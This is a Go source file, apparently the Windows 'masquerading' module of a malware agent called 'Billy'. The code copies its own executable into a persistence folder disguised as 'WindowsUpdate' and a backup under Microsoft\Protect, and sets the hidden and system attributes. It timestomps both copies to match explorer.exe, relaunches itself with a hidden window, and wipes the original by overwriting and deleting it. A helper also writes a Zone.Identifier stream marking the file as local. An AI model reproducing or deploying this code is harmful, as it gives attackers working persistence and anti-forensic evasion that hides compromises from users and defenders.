//go:build windows
// +build windows

package masquerading

import (
	"Billy/agent/internal/logger"
	"Billy/pkg/constants"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"time"
	"unsafe"

	"golang.org/x/sys/windows"
)

type windowsMasquerading struct{}

func newMasquerading() Masquerading {
	return &windowsMasquerading{}
}

func (m *windowsMasquerading) MigrateAndHide(originalPath string) error {
	logger.Info("[*] Stage 2: Migrating to persistent location (Windows)")

	persistDir := constants.PersistenceDir_Windows
	if err := os.MkdirAll(persistDir, 0700); err != nil {

		persistDir = filepath.Join(os.Getenv("TEMP"), "WindowsUpdate")
		if err := os.MkdirAll(persistDir, 0700); err != nil {
			return fmt.Errorf("cannot create persistence dir: %w", err)
		}
	}

	selfData, err := os.ReadFile(originalPath)
	if err != nil {
		return fmt.Errorf("cannot read self: %w", err)
	}
	logger.Info(fmt.Sprintf("[DEBUG] Read %d bytes from %s\n", len(selfData), originalPath))

	tempPath := filepath.Join(persistDir, constants.PersistenceName_Windows+".tmp")
	if err := os.WriteFile(tempPath, selfData, 0755); err != nil {
		return fmt.Errorf("cannot write temp copy: %w", err)
	}

	finalPath := filepath.Join(persistDir, constants.PersistenceName_Windows)
	os.Remove(finalPath)
	if err := os.Rename(tempPath, finalPath); err != nil {

		if err := os.WriteFile(finalPath, selfData, 0755); err != nil {
			return fmt.Errorf("cannot write final copy: %w", err)
		}
		os.Remove(tempPath)
	}

	info, err := os.Stat(finalPath)
	if err != nil {
		return fmt.Errorf("final file not found: %w", err)
	}
	if info.Size() == 0 {
		return fmt.Errorf("final file is empty")
	}
	logger.Info(fmt.Sprintf("[DEBUG] Final file size: %d bytes\n", info.Size()))

	m.setFileAttributes(finalPath)
	m.timestomp(finalPath)

	backupDir := filepath.Join(os.Getenv("APPDATA"), "Microsoft", "Protect")
	os.MkdirAll(backupDir, 0700)
	backupPath := filepath.Join(backupDir, constants.PersistenceName_Windows)
	os.WriteFile(backupPath, selfData, 0755)
	m.setFileAttributes(backupPath)
	m.timestomp(backupPath)

	logger.Info(fmt.Sprintf("[+] Copied to: %s\n", finalPath))
	logger.Info(fmt.Sprintf("[+] Backup at: %s\n", backupPath))
	logger.Info("[*] Respawning from new location...")

	cmd := exec.Command(finalPath)
	cmd.SysProcAttr = &windows.SysProcAttr{
		HideWindow:    true,
		CreationFlags: windows.CREATE_NEW_PROCESS_GROUP,
	}
	cmd.Stdin = nil
	cmd.Stdout = nil
	cmd.Stderr = nil
	if err := cmd.Start(); err != nil {
		return fmt.Errorf("cannot start new instance: %w", err)
	}

	if strings.Contains(strings.ToLower(originalPath), "download") ||
		strings.Contains(strings.ToLower(originalPath), "temp") ||
		strings.Contains(strings.ToLower(originalPath), "desktop") {
		go func() {
			time.Sleep(2 * time.Second)
			m.secureDelete(originalPath)
		}()
	}

	time.Sleep(2000 * time.Millisecond)

	return nil
}

func (m *windowsMasquerading) setFileAttributes(path string) {
	kernel32 := windows.NewLazyDLL("kernel32.dll")
	procSetFileAttributes := kernel32.NewProc("SetFileAttributesW")

	ptr, err := windows.UTF16PtrFromString(path)
	if err != nil {
		return
	}

	const (
		FILE_ATTRIBUTE_HIDDEN              = 0x2
		FILE_ATTRIBUTE_SYSTEM              = 0x4
		FILE_ATTRIBUTE_NOT_CONTENT_INDEXED = 0x2000
	)

	attrs := FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM | FILE_ATTRIBUTE_NOT_CONTENT_INDEXED
	procSetFileAttributes.Call(uintptr(unsafe.Pointer(ptr)), uintptr(attrs))
}

func (m *windowsMasquerading) timestomp(path string) {
	systemFile := filepath.Join(os.Getenv("WINDIR"), "explorer.exe")

	kernel32 := windows.NewLazyDLL("kernel32.dll")
	procCreateFile := kernel32.NewProc("CreateFileW")
	procGetFileTime := kernel32.NewProc("GetFileTime")
	procSetFileTime := kernel32.NewProc("SetFileTime")
	procCloseHandle := kernel32.NewProc("CloseHandle")

	srcPtr, _ := windows.UTF16PtrFromString(systemFile)
	srcHandle, _, _ := procCreateFile.Call(
		uintptr(unsafe.Pointer(srcPtr)),
		uintptr(0x80000000),
		uintptr(0x1),
		0,
		uintptr(0x3),
		0,
		0,
	)

	if srcHandle == 0 || srcHandle == ^uintptr(0) {
		return
	}
	defer procCloseHandle.Call(srcHandle)

	var creationTime, lastAccessTime, lastWriteTime windows.Filetime
	procGetFileTime.Call(srcHandle,
		uintptr(unsafe.Pointer(&creationTime)),
		uintptr(unsafe.Pointer(&lastAccessTime)),
		uintptr(unsafe.Pointer(&lastWriteTime)))
	procCloseHandle.Call(srcHandle)

	dstPtr, _ := windows.UTF16PtrFromString(path)
	dstHandle, _, _ := procCreateFile.Call(
		uintptr(unsafe.Pointer(dstPtr)),
		uintptr(0x40000000),
		uintptr(0x1),
		0,
		uintptr(0x3),
		0,
		0,
	)

	if dstHandle == 0 || dstHandle == ^uintptr(0) {
		return
	}
	defer procCloseHandle.Call(dstHandle)

	procSetFileTime.Call(dstHandle,
		uintptr(unsafe.Pointer(&creationTime)),
		uintptr(unsafe.Pointer(&lastAccessTime)),
		uintptr(unsafe.Pointer(&lastWriteTime)))
}

func (m *windowsMasquerading) writeZoneIdentifier(path string) {
	zoneFile := path + ":Zone.Identifier"
	os.WriteFile(zoneFile, []byte("[ZoneTransfer]\nZoneId=0\n"), 0644)
}

func (m *windowsMasquerading) secureDelete(path string) {
	info, err := os.Stat(path)
	if err != nil {
		os.Remove(path)
		return
	}

	size := info.Size()
	zeros := make([]byte, 4096)

	f, err := os.OpenFile(path, os.O_WRONLY, 0)
	if err != nil {
		os.Remove(path)
		return
	}
	defer f.Close()

	for i := int64(0); i < size; i += 4096 {
		f.WriteAt(zeros, i)
	}

	f.Close()
	os.Remove(path)
}
